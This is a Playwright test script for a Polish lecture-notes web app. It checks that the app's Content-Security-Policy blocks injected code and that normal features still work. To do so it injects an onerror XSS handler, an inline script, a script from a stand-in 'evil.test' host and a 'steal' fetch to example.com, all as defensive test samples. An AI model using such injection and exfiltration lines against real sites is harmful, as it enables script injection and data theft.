# v.24: Content-Security-Policy. Injected code is blocked; normal use (recording, photo, playback, PDF, Word, .ics,
# screenshot import, settings) runs without a single policy violation.
import asyncio, json, os
from playwright.async_api import async_playwright
import cspwait  # noqa: F401 (wait_for_function under the CSP)
RES = []
def ok(n, c, e=''):
    print(('PASS ' if c else 'FAIL ') + n + (' | ' + str(e) if e != '' else '')); RES.append(bool(c))
HERE = os.path.dirname(os.path.abspath(__file__)); FX = os.path.join(HERE, 'fixtures')
WATCH = "document.addEventListener('securitypolicyviolation', e => (window.__csp = window.__csp || []).push(e.effectiveDirective + ' ' + e.blockedURI))"
NOTES = '## Zamiar\n- **Zamiar ewentualny** – godzenie się na skutek (art. 9 k.k.)'
SUM = 'TEMAT: Wina umyślna\n## Najważniejsze\n- zamiar\n## Terminy\n- 2027-01-15 | kolokwium z części ogólnej\n'

async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch(executable_path='/usr/bin/google-chrome', args=['--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream', '--no-sandbox', '--autoplay-policy=no-user-gesture-required'])
        ctx = await b.new_context(viewport={'width': 390, 'height': 844}, service_workers='block', accept_downloads=True)
        await ctx.add_init_script(WATCH)
        page = await ctx.new_page(); errs = []
        page.on('pageerror', lambda e: errs.append(str(e)))
        page.on('dialog', lambda d: asyncio.ensure_future(d.accept()))
        async def groq(route):
            u = route.request.url
            if 'transcriptions' in u: return await route.fulfill(json={'text': 'Mówimy o zamiarze ewentualnym, art. 9 k.k.'})
            if u.endswith('/models'): return await route.fulfill(json={'data': [{'id': 'whisper-large-v3'}, {'id': 'openai/gpt-oss-120b'}]})
            body = json.loads(route.request.post_data); sysm = body['messages'][0]['content']
            txt = SUM if 'TEMAT:' in sysm else json.dumps({'items': [{'date': '2027-01-15', 'time': '', 'text': 'Kolokwium', 'course': 'Prawo karne'}]}) if 'items' in sysm else NOTES
            return await route.fulfill(json={'choices': [{'message': {'content': txt}}]})
        await ctx.route('https://api.groq.com/**', groq)
        await page.goto('http://localhost:8766/index.html')
        csp = await page.evaluate("document.querySelector('meta[http-equiv=Content-Security-Policy]').content")
        ok('policy present, no unsafe script sources', "script-src 'self'" in csp and 'unsafe-eval' not in csp and "script-src 'self' 'unsafe-inline'" not in csp, csp)
        ok('app scripts are files of the app (app.js, theme.js)', await page.evaluate("[...document.scripts].every(s => s.src && /\\/(app|theme)\\.js$/.test(new URL(s.src).pathname))"))

        # 1-2. injected code does not run
        await page.evaluate("""document.querySelector('#app').insertAdjacentHTML('beforeend', '<img src=x onerror="window.__pwn=1">')""")
        await page.wait_for_timeout(400)
        v = await page.evaluate('window.__csp || []')
        ok('inline handler blocked', await page.evaluate('window.__pwn') is None and any(x.startswith('script-src') for x in v), v)
        await page.evaluate("const s = document.createElement('script'); s.textContent = 'window.__pwn2 = 1'; document.body.appendChild(s)")
        await page.wait_for_timeout(200)
        ok('inline script blocked', await page.evaluate('window.__pwn2') is None)
        await page.evaluate("const s = document.createElement('script'); s.src = 'https://evil.test/x.js'; document.body.appendChild(s)")
        await page.wait_for_timeout(300)
        ok('script from another site blocked', any('evil.test' in x for x in await page.evaluate('window.__csp')), await page.evaluate('window.__csp'))
        # 4. data cannot be sent to a plain http address
        r = await page.evaluate("fetch('http://example.com/steal?k=1').then(() => 'sent', () => 'blocked')")
        ok('plain http request blocked', r == 'blocked' and any(x.startswith('connect-src') and 'example.com' in x for x in await page.evaluate('window.__csp')))
        await page.evaluate('window.__csp = []')

        # 3. normal use without violations
        await page.evaluate("localStorage.setItem('slucham_debug', JSON.stringify({minSeg:2,maxSeg:3,notesEverySec:600,noSkip:true,tpm:100000})); localStorage.setItem('slucham_cfg', JSON.stringify({sttKey:'k'}))")
        await page.reload(); await page.wait_for_function('!!DB.db')
        await page.click('[data-act=settings]'); await page.click('[data-act=test]'); await page.wait_for_selector('#testmsg.okc', timeout=10000)
        ok('settings: key check works', 'Działa' in await page.inner_text('#testmsg'))
        await page.click('.back[data-act=home]') if await page.locator('.back[data-act=home]').count() else await page.evaluate("go('home')")
        await page.fill('#course', 'Prawo karne'); await page.click('[data-act=start]'); await page.wait_for_selector('#timer'); await page.wait_for_timeout(4000)
        await page.click('[data-act=photo]'); await page.set_input_files('#camf', os.path.join(HERE, 'slide.jpg')); await page.wait_for_timeout(1500)
        await page.wait_for_timeout(4000); await page.click('[data-act=stop]')
        await page.wait_for_selector('.doc-title', timeout=60000); await page.wait_for_timeout(800)
        ok('recording, notes and photo', await page.locator('.photo-strip img').count() == 1 and 'Zamiar' in await page.inner_text('.paper'))
        await page.click('.photo-strip .tphoto'); await page.click('#viewer', position={'x': 10, 'y': 400})
        await page.click('#trbox summary'); await page.locator('button.tseg').first.click(); await page.wait_for_timeout(1500)
        ok('playback (blob audio)', await page.evaluate('PLAYER.el && !PLAYER.el.paused && PLAYER.el.src.startsWith("blob:")'))
        await page.click('[data-act=pstop]')
        async with page.expect_download() as dl: await page.click('[data-act=docx]')
        ok('Word download', (await dl.value).suggested_filename.endswith('.docx'))
        # a short test recording gets no summary, so the deadline is added directly
        await page.evaluate("LECT[0].events = [{id:'ecsp1', date:'2027-01-15', time:'10:00', text:'Kolokwium', src:'auto'}]; render()")
        async with page.expect_download() as dl: await page.locator('.events [data-act=ics]').first.click()
        ok('.ics download', (await dl.value).suggested_filename.endswith('.ics'))
        # PDF with pdf.js and its worker
        await page.click('.eyebrow.linkish'); await page.click('#matpanel [data-act=matadd]'); await page.set_input_files('#matf', os.path.join(FX, 'law.pdf'))
        await page.wait_for_selector('#matname'); await page.click('[data-act=matkind][data-k=law]'); await page.click('[data-act=matgo]')
        await page.wait_for_function('!MAT_PENDING', timeout=60000)
        ok('PDF read (pdf.js + worker)', await page.evaluate("MATS.length === 1 && MATS[0].kind === 'law' && MATS[0].chars > 200"), await page.evaluate('MATS.map(m => [m.kind, m.chars])'))
        # screenshot import: thumbnails are data: images
        await page.evaluate("go('evimport')"); await page.set_input_files('#impimgf', os.path.join(HERE, 'slide.jpg')); await page.wait_for_selector('.imp-thumb img')
        ok('screenshot thumbnail shown', await page.evaluate("document.querySelector('.imp-thumb img').naturalWidth > 0"))
        await page.evaluate("go('cal')"); await page.wait_for_timeout(300)
        v = await page.evaluate('window.__csp || []')
        ok('no policy violations in normal use', not v, v)
        ok('no page errors', not errs, errs)
        await b.close()
    print('\n%d/%d passed' % (sum(RES), len(RES)))
asyncio.run(main())
